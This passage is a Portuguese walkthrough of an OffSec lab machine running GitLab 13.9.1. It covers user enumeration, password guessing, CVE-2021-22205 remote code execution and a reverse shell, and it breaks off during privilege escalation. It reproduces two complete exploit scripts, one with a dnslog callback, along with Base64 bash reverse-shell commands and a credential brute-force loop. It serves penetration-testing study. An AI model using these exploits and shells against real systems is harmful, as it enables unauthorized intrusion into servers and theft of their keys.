---
tags:
  - offsec
  - pg-practice
  - gitlab
  - cve-2021-22205
  - rce
  - docker
  - symlink
  - wildcard
  - privilege-escalation
alvo: 192.168.134.182
hostname: breakout
servico: GitLab Community Edition 13.9.1, SSH
cve: CVE-2021-22205
nivel: intermediário
status: concluído
data: 2026-07-17
---

# Breakout — GitLab 13.9.1, CVE-2021-22205 e cron `zip` com curinga

## Como usar este documento

Este é o registro cronológico da exploração real. Os comandos indicam explicitamente se foram executados no Kali, no contêiner como `git`, no host como `coaran` ou no host como `root`. As saídas são as que foram obtidas; quando reduzidas, estão marcadas como truncadas. Ajuste somente o endereço do atacante caso sua VPN atribua outro IP.

## Índice

- [Como pensar](#como-pensar)
- [Pré-requisitos e valores descobertos](#pré-requisitos-e-valores-descobertos)
- [Fase 1 — conectividade e portas](#fase-1--conectividade-e-portas)
- [Fase 2 — enumeração de usuários](#fase-2--enumeração-de-usuários)
- [Fase 3 — credencial fraca e versão](#fase-3--credencial-fraca-e-versão)
- [Fase 4 — pesquisa e RCE no GitLab](#fase-4--pesquisa-e-rce-no-gitlab)
- [Fase 5 — troubleshooting do primeiro PoC](#fase-5--troubleshooting-do-primeiro-poc)
- [Fase 6 — shell como git](#fase-6--shell-como-git)
- [Fase 7 — volume Docker e acesso como coaran](#fase-7--volume-docker-e-acesso-como-coaran)
- [Fase 8 — descoberta do cron root](#fase-8--descoberta-do-cron-root)
- [Fase 9 — symlink, ZIP e chave do root](#fase-9--symlink-zip-e-chave-do-root)
- [Fase 10 — provas](#fase-10--provas)
- [Troubleshooting](#troubleshooting)
- [Causa-raiz e correções](#causa-raiz-e-correções)
- [Limpeza](#limpeza)
- [Cadeia de exploração](#cadeia-de-exploração)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Auditoria obrigatória](#auditoria-obrigatória)

## Como pensar

```text
Kali/tun0 (192.168.45.240)
  -> GitLab :80
  -> /users/<nome>/exists diferencia usuário válido
  -> michelle:michelle
  -> /api/v4/version = 13.9.1
  -> DjVu/ExifTool (CVE-2021-22205)
  -> reverse shell no contêiner como git (UID 998)
  -> volume /var/log/gitlab mapeado em /srv/gitlab/logs no host
  -> chave residual mykey permite SSH como coaran
  -> pspy observa cron root: zip -r com todos os itens de /srv/gitlab/logs/*
  -> git cria symlink root_id_rsa -> /root/.ssh/id_rsa no volume
  -> zip do host segue o symlink e copia a chave para log_backup.zip
  -> coaran extrai a chave
  -> SSH root@127.0.0.1
  -> uid=0 e /root/proof.txt
```

O raciocínio central é atravessar duas fronteiras. Primeiro, o parser de imagens transforma um upload em execução de comandos dentro do contêiner. Depois, um volume compartilhado permite que um arquivo criado no contêiner seja processado por um cron do host. O curinga `*` inclui tudo que estiver sob o diretório de logs, e o `zip -r`, sem a opção `-y`, segue links simbólicos e arquiva o conteúdo apontado.

## Pré-requisitos e valores descobertos

| Item | Valor real desta sessão | Origem |
|---|---|---|
| Alvo | `192.168.134.182` | fornecido pelo laboratório |
| Atacante/VPN | `192.168.45.240` em `tun0` | `ip route get 192.168.134.182` |
| Callback | TCP `4444` | listener iniciado com `nc` |
| Servidor de artefatos | TCP `8000` | `python3 -m http.server` |
| Ferramentas | `nmap`, `curl`, `ffuf`, `jq`, `git`, `python3`, `djvumake`, `nc`, `pspy64`, `ssh`, `unzip` | usadas nos comandos abaixo |
| Wordlist | `/usr/share/seclists/Usernames/Names/names.txt` | SecLists local |

> O IP `192.168.45.240` muda conforme a VPN. Nesta execução ele foi escolhido porque a rota para o alvo declarou `src 192.168.45.240`.

## Fase 1 — conectividade e portas

### O que fazer

**Objetivo:** validar a rota VPN e enumerar toda a superfície TCP com o `nmap`.

```bash
# Shell do atacante — Kali
ip route get 192.168.134.182
ping -c 2 -W 2 192.168.134.182
nmap -Pn -n -sC -sV -p- --min-rate 1500 -oA /root/lab-192.168.134.182/nmap-all 192.168.134.182
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `ip route get` | pergunta ao kernel qual rota/interface alcança um IP | obtém a origem real do callback |
| `-c 2` | envia dois ICMP Echo Requests | teste curto de alcance |
| `-W 2` | limita a espera de cada resposta a dois segundos | evita espera longa |
| `-Pn` | não depende de descoberta ICMP do Nmap | varre mesmo se ping fosse filtrado |
| `-n` | não resolve DNS | reduz ruído e atraso |
| `-sC` / `-sV` | scripts NSE padrão e detecção de versão | identifica aplicação nas portas |
| `-p-` | testa as 65.535 portas TCP | evita perder serviço fora do padrão |
| `--min-rate 1500` | solicita taxa mínima de pacotes | acelera uma VPN estável |
| `-oA caminho` | salva nos formatos normal, XML e grepable | preserva evidência bruta |

### Saída obtida

```text
192.168.134.182 via 192.168.45.254 dev tun0 src 192.168.45.240 uid 0
64 bytes from 192.168.134.182: icmp_seq=1 ttl=61 time=159 ms

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3
80/tcp open  http    nginx
| http-title: Sign in · GitLab
|_Requested resource was http://192.168.134.182/users/sign_in
```

### O que observar

Somente `22/tcp` e `80/tcp` estavam abertas. O título e o redirecionamento identificaram GitLab atrás do nginx. A mesma saída forneceu `tun0` e `192.168.45.240`, usados mais tarde no callback.

### Por quê / Decisão

Com uma aplicação web identificada, a próxima pergunta ofensiva foi: “há comportamento pré-autenticação que revele contas válidas?”. Isso é relevante porque o cenário menciona credencial fraca e RCE inicialmente tratado como autenticado.

## Fase 2 — enumeração de usuários

### O que fazer

**Objetivo:** usar `curl` para comparar o endpoint de existência e `ffuf` para repetir o teste sobre uma lista de nomes.

```bash
# Shell do atacante — Kali
curl -sS http://192.168.134.182/users/root/exists
curl -sS http://192.168.134.182/users/test/exists

ffuf -u 'http://192.168.134.182/users/FUZZ/exists' \
  -w /usr/share/seclists/Usernames/Names/names.txt \
  -mr '"exists":true' -t 20 -timeout 10 -rate 100 \
  -noninteractive -o /root/lab-192.168.134.182/ffuf-users.json -of json

jq -r '.results[] | [.input.FUZZ,.status,.length] | @tsv' \
  /root/lab-192.168.134.182/ffuf-users.json
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-sS` | silencia progresso, mas mantém erros | deixa visível somente a resposta útil |
| `FUZZ` | marcador substituído por cada palavra | posiciona o candidato dentro da URL |
| `-w` | escolhe a wordlist | usa nomes próprios em vez de diretórios web |
| `-mr` | mantém resposta por expressão regular | aceita somente JSON com `exists:true` |
| `-t 20` | vinte workers concorrentes | equilibra velocidade e estabilidade |
| `-rate 100` | limita a 100 requisições/s | evita sobrecarregar a instância |
| `-o` / `-of json` | grava o resultado em JSON | permite validação posterior pelo `jq` |
| `|` | envia a saída à próxima ferramenta | encadeia parse/visualização |
| `jq -r` | extrai texto sem aspas JSON | apresenta nome, status e tamanho |

### Saída obtida

```text
root {"exists":true}
test {"exists":false}

michelle  200  15
root      200  15
```

### O que observar

O corpo muda de forma determinística. Isso é enumeração de usuários: a aplicação confirma se uma identidade existe antes da autenticação. O caminho `/users/admin/exists` retornou `302`, pois `admin` colide com uma rota reservada; por isso o filtro foi feito pelo conteúdo JSON e não apenas pelo status HTTP.

### Por quê / Decisão

`michelle` é uma conta humana e, portanto, a candidata mais plausível para senhas padrão ou reutilizadas. `root` também existe no GitLab, mas não foi necessário forçar essa conta privilegiada.

## Fase 3 — credencial fraca e versão

### O que fazer

**Objetivo:** reproduzir o formulário com `curl`, incluindo cookie e token CSRF, e testar uma lista curta de senhas coerentes com o nome enumerado.

```bash
# Shell do atacante — Kali (laço realmente executado)
for pass in password Password123 password123 michelle gitlab GitLab123 Welcome123 changeme letmein 12345678; do
  jar=$(mktemp); page=$(mktemp); hdr=$(mktemp)
  curl -sS -c "$jar" http://192.168.134.182/users/sign_in -o "$page"
  token=$(perl -ne 'print $1 if /name="authenticity_token" value="([^"]+)/' "$page" | sed 's/&#x2F;/\//g; s/&amp;/\&/g')
  curl -sS -b "$jar" -c "$jar" -D "$hdr" -o /dev/null -X POST \
    http://192.168.134.182/users/sign_in \
    --data-urlencode "authenticity_token=$token" \
    --data-urlencode 'user[login]=michelle' \
    --data-urlencode "user[password]=$pass" \
    --data-urlencode 'user[remember_me]=0'
  http_code=$(awk 'NR==1 {print $2}' "$hdr")
  location=$(awk 'tolower($1)=="location:" {print $2}' "$hdr" | tr -d '\r')
  printf 'michelle:%s code=%s location=%s\n' "$pass" "$http_code" "$location"
  if [ "$http_code" = 302 ] && [ "$location" != 'http://192.168.134.182/users/sign_in' ]; then break; fi
done
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| laço `for` / `do` / `done` | repete o bloco para cada senha | teste pequeno e controlado |
| `mktemp` | cria arquivos temporários únicos | separa cookies, HTML e cabeçalhos |
| `-c` / `-b` | salva e envia cookies | mantém a mesma sessão CSRF |
| `-D` | salva cabeçalhos de resposta | diferencia falha `200` de sucesso `302` |
| `--data-urlencode` | codifica cada campo de formulário | preserva caracteres especiais do token |
| substituição de comando `$(` + comando + `)` | executa o comando interno e usa sua saída | captura token, status e `Location` |
| `|` | passa a saída para `sed` ou `tr` | normaliza entidades HTML e CRLF |
| `&&` | exige que as duas condições sejam verdadeiras | interrompe apenas em login real |
| `break` | encerra o laço | evita testes desnecessários após sucesso |

### Saída obtida

```text
michelle:password code=200 location=
michelle:Password123 code=200 location=
michelle:password123 code=200 location=
michelle:michelle code=302 location=http://192.168.134.182/
```

> A primeira versão do laço usou a variável `status`, reservada e somente leitura no zsh, e falhou com `zsh:1: read-only variable: status`. A correção real foi renomeá-la para `http_code`.

Após refazer o login em um cookie jar persistente, a versão foi consultada:

```bash
# Shell do atacante — Kali; sessão autenticada já estabelecida acima
curl -sS -b /root/lab-192.168.134.182/michelle.cookies \
  http://192.168.134.182/api/v4/version
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-b caminho` | envia os cookies salvos | prova que a consulta ocorre na sessão de Michelle |
| `/api/v4/version` | endpoint de versão da API v4 | retorna build exata em formato estruturado |

### Saída obtida

```json
{"version":"13.9.1","revision":"03979b4aaf0"}
```

### Por quê / Decisão

A GitLab 13.9.1 está no intervalo vulnerável da CVE-2021-22205: `13.9.0` até `13.9.5`. Referências usadas: https://about.gitlab.com/blog/action-needed-in-response-to-cve2021-22205/ e https://www.cve.org/CVERecord?id=CVE-2021-22205.

## Fase 4 — pesquisa e RCE no GitLab

### Técnica descrita pelo laboratório versus vetor validado

O enunciado chama o RCE de autenticado, e a sessão `michelle:michelle` foi realmente obtida e usada para consultar a versão. Entretanto, o PoC que concluiu a cadeia abriu sua própria sessão pré-login, obteve o token CSRF público e enviou o upload a `/uploads/user` sem reutilizar o cookie autenticado de Michelle. Portanto, nesta execução, a autenticação foi uma etapa real de enumeração/versionamento, mas o vetor final de CVE-2021-22205 foi **não autenticado**. Essa classificação é consistente com o comunicado posterior do fabricante: https://about.gitlab.com/blog/action-needed-in-response-to-cve2021-22205/.

### Conceito do zero

O GitLab Workhorse encaminhava imagens para o ExifTool remover metadados. Um arquivo com estrutura DjVu podia conter uma anotação cujo texto era interpretado pelo Perl durante a conversão de escapes. O fragmento `qx{comando}` é uma construção Perl que executa um comando de sistema. Assim, uma “imagem” especialmente montada atravessava o upload e chegava a um interpretador de comandos.

Fluxo de interpretação:

```text
shell do Kali -> exploit.py -> multipart/form-data -> /uploads/user
-> GitLab Workhorse -> ExifTool/Perl -> qx{comando}
-> /bin/sh no contêiner -> callback para o Kali
```

O PoC funcional foi obtido em https://github.com/mr-r3bot/Gitlab-CVE-2021-22205. O artefato foi criado no Kali, inspecionado e mantido no caminho absoluto mostrado abaixo:

```bash
# Shell do atacante — Kali
git clone -q https://github.com/mr-r3bot/Gitlab-CVE-2021-22205.git \
  /root/lab-192.168.134.182/mr-r3bot
find /root/lab-192.168.134.182/mr-r3bot -maxdepth 2 -type f -print
sed -n '1,240p' /root/lab-192.168.134.182/mr-r3bot/exploit.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `git clone` | baixa uma cópia versionada do repositório | preserva o PoC e sua origem |
| `-q` | reduz mensagens de progresso | mantém a evidência legível |
| caminho absoluto final | define onde o clone fica no Kali | permite localizar o mesmo arquivo depois |
| `find` com o caminho do clone e `-type f` | revela os arquivos criados | verifica o ciclo de vida antes da execução |
| `sed -n '1,240p'` | imprime o intervalo solicitado | inspeção integral porque o script tinha menos de 240 linhas |

Saída de verificação relevante:

```text
/root/lab-192.168.134.182/mr-r3bot/README.md
/root/lab-192.168.134.182/mr-r3bot/exploit.py
```

> ⚠️ O script abaixo cria `rce.txt` e `rce.jpg` no diretório atual e executa `rm rce.jpg && rm rce.txt` ao terminar. Por isso ele foi rodado somente no diretório dedicado do laboratório.

O conteúdo integral executado foi:

```python
import requests
from bs4 import BeautifulSoup
import base64
import random
import os
import argparse

parser = argparse.ArgumentParser(description='GitLab < 13.10.3 Unauthenticated RCE')
parser.add_argument('-t', help='URL (Eg: http://gitlab.example.com)', required=True)
parser.add_argument('-c', help='Command to execute', required=True)
args = parser.parse_args()

gitlab_url = args.t
command = args.c
session = requests.Session()

r = session.get(gitlab_url + "/users/sign_in")
soup = BeautifulSoup(r.text, features="lxml")
token = soup.findAll('meta')[16].get("content")

rce_payload = f'(metadata\\n\\t(Copyright "\\\\\\n" . qx{{{command}}} . \\\\\\n" b ") )\\n'.encode()
with open("rce.txt", "wb") as text_file:
    text_file.write(rce_payload)

check = os.popen('which djvumake').read()
if (check == ""):
    exit("djvumake not installed. Install by running command : sudo apt install djvulibre-bin")

os.system("djvumake rce.djvu INFO=0,0 BGjp=/dev/null ANTa=rce.txt && mv rce.djvu rce.jpg")
upload_file_url = f"{gitlab_url}/uploads/user"
cookies = {'sidebar_collapsed': 'false', 'event_filter': 'all',
           'hide_auto_devops_implicitly_enabled_banner_1': 'false',
           "_gitlab_session": session.cookies["_gitlab_session"]}
files = {"file": ("rce.jpg", open("rce.jpg", "rb"), "image/jpeg")}
resp = session.post(url=upload_file_url, files=files,
    headers={"X-CSRF-Token": token, "Referer": upload_file_url,
             "Accept": "application/json"}, cookies=cookies)

if "The change you requested was rejected." in resp.text:
    exit("[x] Upload file failed")
elif "Failed to process image" in resp.text:
    print("[+] RCE triggered successfully")

os.system("rm rce.jpg && rm rce.txt")
```

### Como o argumento entra no payload

O valor passado em `-c` é interpolado dentro de `qx{{{command}}}` na anotação DjVu `Copyright`. O arquivo é criado por `djvumake`, renomeado para `.jpg` e enviado no campo multipart `file` a `/uploads/user`. O ExifTool interpreta a anotação e o Perl executa o texto entre `qx{}`.

## Fase 5 — troubleshooting do primeiro PoC

### Tentativa que não concluiu o acesso

**Objetivo:** testar primeiro um PoC com blob DjVu estático, clonado de https://github.com/Al1ex/CVE-2021-22205.

```bash
# Shell do atacante — Kali
git clone -q https://github.com/Al1ex/CVE-2021-22205.git \
  /root/lab-192.168.134.182/CVE-2021-22205
find /root/lab-192.168.134.182/CVE-2021-22205 -maxdepth 2 -type f -print
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `git clone -q` | baixa o repositório sem progresso verboso | preserva exatamente o artefato tentado |
| destino absoluto | fixa o caminho no Kali | torna o comando posterior reproduzível |
| `find -maxdepth 2 -type f` | lista arquivos regulares até dois níveis | confirmou o script, README e imagens do repositório |

```bash
# Shell do atacante — Kali
python3 /root/lab-192.168.134.182/CVE-2021-22205/CVE-2021-22205.py \
  -a true -t http://192.168.134.182 \
  -c "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC80NDQ0IDA+JjE=|base64 -d|bash"
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-a true` | seleciona o modo de ataque do PoC | envia o upload malicioso |
| `-t` | define a URL alvo | aponta para o GitLab identificado |
| `-c` | define o comando inserido em `qx{}` | transporta o reverse shell |
| `echo` seguido do texto Base64 | imprime o payload codificado | evita redirecionamentos dentro de várias camadas de aspas |
| `| base64 -d | bash` | decodifica e entrega ao Bash | reconstrói o comando somente no alvo |
| Base64 | codificação, não criptografia | reduz problemas de caracteres especiais |

### Saída obtida

```text
[+] 目标 http://192.168.134.182 存在漏洞
[+] 请到dnslog或主机检查执行结果
```

O listener não recebeu conexão. Chamadas de teste com `curl`, `wget`, `busybox wget` e Perl também não produziram callback. Portanto, “Failed to process image” confirmava que o upload chegava ao parser, mas não bastava para provar que aquele blob executou o comando.

> O script integral dessa tentativa foi preservado abaixo exatamente como executado; ele não é o PoC que concluiu a cadeia:

```python
import requests
from bs4 import BeautifulSoup
import base64
import random
import sys
import os
import argparse

requests.packages.urllib3.disable_warnings()

def title():
    print("""
	  ______     _______     ____   ___ ____  _      ____  ____  ____   ___  ____  
	 / ___\ \   / / ____|   |___ \ / _ \___ \/ |    |___ \|___ \|___ \ / _ \| ___| 
	| |    \ \ / /|  _| _____ __) | | | |__) | |_____ __) | __) | __) | | | |___ \ 
	| |___  \ V / | |__|_____/ __/| |_| / __/| |_____/ __/ / __/ / __/| |_| |___) |
 	\____ |  \_/  |_____|   |_____|\___/_____|_|    |_____|_____|_____|\___/|____/ 

 	                                Author:Al1ex@Heptagram
                                Github:https://github.com/Al1ex                             
    	""")
    print('''
        验证模式：python CVE-2021-22205.py -v true -t target_url 
        攻击模式：python CVE-2021-22205.py -a true -t target_url -c command 
        批量检测：python CVE-2021-22205.py -s true -f file 
        ''')    

def check(target_url):
    session = requests.Session()
    try:
        req1 = session.get(target_url.strip("/") + "/users/sign_in", verify=False)
        soup = BeautifulSoup(req1.text, features="lxml")
        token = soup.findAll('meta')[16].get("content")
        data = "\r\n------WebKitFormBoundaryIMv3mxRg59TkFSX5\r\nContent-Disposition: form-data; name=\"file\"; filename=\"test.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nAT&TFORM\x00\x00\x03\xafDJVMDIRM\x00\x00\x00.\x81\x00\x02\x00\x00\x00F\x00\x00\x00\xac\xff\xff\xde\xbf\x99 !\xc8\x91N\xeb\x0c\x07\x1f\xd2\xda\x88\xe8k\xe6D\x0f,q\x02\xeeI\xd3n\x95\xbd\xa2\xc3\"?FORM\x00\x00\x00^DJVUINFO\x00\x00\x00\n\x00\x08\x00\x08\x18\x00d\x00\x16\x00INCL\x00\x00\x00\x0fshared_anno.iff\x00BG44\x00\x00\x00\x11\x00J\x01\x02\x00\x08\x00\x08\x8a\xe6\xe1\xb17\xd9*\x89\x00BG44\x00\x00\x00\x04\x01\x0f\xf9\x9fBG44\x00\x00\x00\x02\x02\nFORM\x00\x00\x03\x07DJVIANTa\x00\x00\x01P(metadata\n\t(Copyright \"\\\n\" . qx{curl `whoami`.82sm53.dnslog.cn} . \\\n\" b \") )                                                                                                                                                                                                                                                                                                                                                                                                                                     \n\r\n------WebKitFormBoundaryIMv3mxRg59TkFSX5--\r\n\r\n"
        headers = {
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36",
            "Connection": "close",
            "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryIMv3mxRg59TkFSX5",
            "X-CSRF-Token": f"{token}", "Accept-Encoding": "gzip, deflate"}
        flag = 'Failed to process image'
        req2 = session.post(target_url.strip("/") + "/uploads/user", data=data, headers=headers, verify=False)
        if flag in req2.text:
            print("[+] 目标 {} 存在漏洞".format(target_url))
        else:
            print("[-] 目标 {} 不存在漏洞".format(target_url))
    except Exception as e:
        print(e)

def attack(target_url,command):
    session = requests.Session()
    try:
        req1 = session.get(target_url.strip("/") + "/users/sign_in", verify=False)
        soup = BeautifulSoup(req1.text, features="lxml")
        token = soup.findAll('meta')[16].get("content")
        data = "\r\n------WebKitFormBoundaryIMv3mxRg59TkFSX5\r\nContent-Disposition: form-data; name=\"file\"; filename=\"test.jpg\"\r\nContent-Type: image/jpeg\r\n\r\nAT&TFORM\x00\x00\x03\xafDJVMDIRM\x00\x00\x00.\x81\x00\x02\x00\x00\x00F\x00\x00\x00\xac\xff\xff\xde\xbf\x99 !\xc8\x91N\xeb\x0c\x07\x1f\xd2\xda\x88\xe8k\xe6D\x0f,q\x02\xeeI\xd3n\x95\xbd\xa2\xc3\"?FORM\x00\x00\x00^DJVUINFO\x00\x00\x00\n\x00\x08\x00\x08\x18\x00d\x00\x16\x00INCL\x00\x00\x00\x0fshared_anno.iff\x00BG44\x00\x00\x00\x11\x00J\x01\x02\x00\x08\x00\x08\x8a\xe6\xe1\xb17\xd9*\x89\x00BG44\x00\x00\x00\x04\x01\x0f\xf9\x9fBG44\x00\x00\x00\x02\x02\nFORM\x00\x00\x03\x07DJVIANTa\x00\x00\x01P(metadata\n\t(Copyright \"\\\n\" . qx{"+  command +"} . \\\n\" b \") )                                                                                                                                                                                                                                                                                                                                                                                                                                     \n\r\n------WebKitFormBoundaryIMv3mxRg59TkFSX5--\r\n\r\n"
        headers = {
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36",
            "Connection": "close",
            "Content-Type": "multipart/form-data; boundary=----WebKitFormBoundaryIMv3mxRg59TkFSX5",
            "X-CSRF-Token": f"{token}", "Accept-Encoding": "gzip, deflate"}
        flag = 'Failed to process image'
        req2 = session.post(target_url.strip("/") + "/uploads/user", data=data, headers=headers, verify=False)
        if flag in req2.text:
            print("[+] 目标 {} 存在漏洞".format(target_url))
            print("[+] 请到dnslog或主机检查执行结果")
        else:
            print("[-] 目标 {} 不存在漏洞".format(target_url))
    except Exception as e:
        print(e)

def scan(file):
    for url_link in open(file, 'r', encoding='utf-8'):
            if url_link.strip() != '':
                url_path = format_url(url_link.strip())
                check(url_path)

def format_url(url):
    try:
        if url[:4] != "http":
            url = "https://" + url
            url = url.strip()
        return url
    except Exception as e:
        print('URL 错误 {0}'.format(url))    

def main():
    parser = argparse.ArgumentParser(description='GitLab < 13.10.3 RCE')
    parser.add_argument('-v', '--verify', type=bool,help=' 验证模式 ')
    parser.add_argument('-t', '--target', type=str, help=' 目标URL ')

    parser.add_argument('-a', '--attack', type=bool, help=' 攻击模式 ')
    parser.add_argument('-c', '--command', type=str, help=' 执行命令 ')

    parser.add_argument('-s', '--scan', type=bool, help=' 批量模式 ')
    parser.add_argument('-f', '--file', type=str, help=' 文件路径 ')


    args = parser.parse_args()

    verify_model = args.verify
    target_url   = args.target

    attack_model = args.attack
    command = args.command

    scan_model = args.scan
    file = args.file

    if verify_model is True and target_url !=None:
        check(target_url)
    elif attack_model is True and target_url != None and command != None:
        attack(target_url,command)
    elif scan_model is True and file != None:
        scan(file)
    else:
        sys.exit(0)   

if __name__ == '__main__':
    title()
    main()
```

### Teste discriminante com o PoC reconstruído

```bash
# Shell do atacante — Kali
python3 -m http.server 8000 --bind 0.0.0.0

cd /root/lab-192.168.134.182/mr-r3bot
python3 exploit.py -t http://192.168.134.182 \
  -c 'wget http://192.168.45.240:8000/fresh-payload'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-m http.server` | executa o módulo HTTP da biblioteca Python | observa callback sem depender de shell interativo |
| `8000` | porta de escuta | porta local escolhida e livre |
| `--bind 0.0.0.0` | escuta em todas as interfaces | inclui `tun0` |
| `cd` | muda o diretório atual | o PoC cria arquivos temporários no diretório de trabalho |
| `wget URL` | requisita uma URL pelo alvo | prova execução e conectividade de retorno |

### Callback bruto obtido

```text
192.168.134.182 - - [17/Jul/2026 13:18:43] code 404, message File not found
192.168.134.182 - - [17/Jul/2026 13:18:43] "GET /fresh-payload HTTP/1.1" 404 -
```

O `404` é irrelevante: o objetivo era observar a requisição chegando. O callback bruto prova que o comando executou e que `192.168.45.240:8000` estava alcançável. A mudança técnica foi usar um PoC que reconstrói o DjVu com `djvumake` a cada comando.

## Fase 6 — shell como git

### O que fazer

**Objetivo:** receber o callback interativo com `nc` e enviar um payload sem caracteres de redirecionamento visíveis ao PoC.

```bash
# Terminal 1 — shell do atacante
nc -lvnp 4444

# Terminal 2 — shell do atacante
printf %s "bash -i >& /dev/tcp/192.168.45.240/4444 0>&1" | base64 -w0
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` / `-v` | listener e modo verboso | aceita e mostra a conexão |
| `-n` / `-p 4444` | sem DNS e porta local | callback previsível |
| `printf %s` | imprime sem newline extra | evita alterar o payload codificado |
| `>&` / `0>&1` | liga stdout, stderr e stdin ao socket TCP | forma o reverse shell Bash |
| `|` | passa bytes ao codificador | não cria arquivo intermediário |
| `base64 -w0` | codifica sem quebra de linha | produz argumento de uma linha |

### Saída obtida

```text
YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC80NDQ0IDA+JjE=
```

```bash
# Terminal 2 — transporte completo realmente executado
cd /root/lab-192.168.134.182/mr-r3bot
python3 exploit.py -t http://192.168.134.182 \
  -c 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC80NDQ0IDA+JjE=|base64 -d|bash'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `base64 -d` | decodifica os bytes | recupera o reverse shell no contêiner |
| segundo `|` | envia o texto decodificado ao Bash | executa sem arquivo em disco |
| aspas simples externas | impedem o Kali de interpretar pipes | o comando deve ser transportado, não executado localmente |

**Payload executado no alvo — não executar isoladamente no atacante:** `id; whoami; hostname; pwd` foi digitado somente após o callback.

### Saída obtida

```text
connect to [192.168.45.240] from (UNKNOWN) [192.168.134.182] 43330
bash: no job control in this shell
git@breakout:~/gitlab-workhorse$ id; whoami; hostname; pwd
uid=998(git) gid=998(git) groups=998(git)
git
breakout
/var/opt/gitlab/gitlab-workhorse
```

## Fase 7 — volume Docker e acesso como coaran

### O que fazer

**Objetivo:** identificar montagens que cruzam o contêiner e procurar artefatos legíveis.

```bash
# Shell remoto — contêiner, usuário git
mount | head -40
ls -lah --full-time /var/opt/gitlab/backups
head -3 /var/opt/gitlab/backups/mykey
ssh-keygen -lf /var/opt/gitlab/backups/mykey
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `mount` | lista filesystems e bind mounts | distingue contêiner do host e acha volumes |
| `| head -40` | limita a visualização às primeiras linhas | saída truncada — a real é maior |
| `--full-time` | mostra timestamp preciso | identifica artefatos antigos/residuais |
| `head -3` | lê apenas o cabeçalho | valida formato sem imprimir toda a chave |
| `ssh-keygen -l -f` | calcula fingerprint de uma chave | confirma integridade e identidade comentada |

### Saída obtida

```text
overlay on / type overlay (lista de camadas omitida; saída truncada — a real é maior)
/dev/sda2 on /etc/gitlab type ext4 (rw,relatime)
/dev/sda2 on /var/log/gitlab type ext4 (rw,relatime)
/dev/sda2 on /var/opt/gitlab type ext4 (rw,relatime)

-rwxr-xr-x 1 root root 2.6K 2022-03-03 18:37:22 /var/opt/gitlab/backups/mykey
-----BEGIN OPENSSH PRIVATE KEY-----
3072 SHA256:ELxfNDSJfyjudSlilpOR8ZVoCfjWRngkkktMwgcOSJU coaran@breakout (RSA)
```

O arquivo `mykey` era um resíduo já existente no laboratório. Ele não autenticou como root; o teste discriminante mostrou que autenticava como `coaran`:

```bash
# Shell remoto — contêiner, usuário git
ssh -o BatchMode=yes -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -i /var/opt/gitlab/backups/mykey \
  coaran@192.168.134.182 'id; hostname'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `BatchMode=yes` | proíbe prompt de senha | resultado prova autenticação por chave |
| `StrictHostKeyChecking=no` | aceita a host key nesta sessão de laboratório | evita prompt no shell precário |
| `UserKnownHostsFile=/dev/null` | não grava host key no perfil | reduz alteração persistente |
| `-i` | escolhe a chave privada | usa o artefato validado |
| comando entre aspas | executa remotamente e retorna | confirma usuário e hostname |

### Saída obtida

```text
uid=1000(coaran) gid=1000(coaran) groups=1000(coaran)
breakout
```

## Fase 8 — descoberta do cron root

### O que fazer

**Objetivo:** inspecionar o script de backup e usar `pspy` para observar processos root sem privilégios.

```bash
# Shell remoto — host, usuário coaran
find /opt/backups -maxdepth 2 -printf '%M %u:%g %TY-%Tm-%Td %TH:%TM:%TS %s %p -> %l\n'
cat /opt/backups/backup.sh
unzip -l /opt/backups/log_backup.zip | head -40
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `find /opt/backups` | enumera o diretório de backup | revela o script antes de lê-lo |
| `-maxdepth 2` | limita profundidade | mantém a busca focada |
| `-printf` | imprime permissão, dono, timestamp, caminho e link | evidencia quem controla cada artefato |
| `unzip -l` | lista o ZIP sem extrair | mostra a árvore arquivada |
| `| head -40` | mostra amostra | saída truncada — a real é maior |

### Saída obtida

```text
-rw-r--r-- root:root 63 /opt/backups/backup.sh
-rw-r--r-- root:root 1732596 /opt/backups/log_backup.zip

/usr/bin/zip -r /opt/backups/log_backup.zip /srv/gitlab/logs/*

Archive: /opt/backups/log_backup.zip
  Length  Date       Time  Name
       0  2026-07-17 17:16 srv/gitlab/logs/gitlab-workhorse/
```

O script não mostrava o agendamento. Para provar usuário e periodicidade, foi usado o binário oficial `pspy64` v1.2.1 de https://github.com/DominicBreuker/pspy/releases/tag/v1.2.1, servido pelo Kali.

```bash
# Kali
wget -q https://github.com/DominicBreuker/pspy/releases/download/v1.2.1/pspy64 \
  -O /root/lab-192.168.134.182/pspy64
sha256sum /root/lab-192.168.134.182/pspy64

# Host remoto como coaran
```

> ⚠️ O próximo bloco sobrescreve `/tmp/pspy64` e `/tmp/pspy.log` no host. Os caminhos temporários foram escolhidos especificamente para este laboratório.

```bash
# Host remoto como coaran
wget -q http://192.168.45.240:8000/pspy64 -O /tmp/pspy64
chmod +x /tmp/pspy64
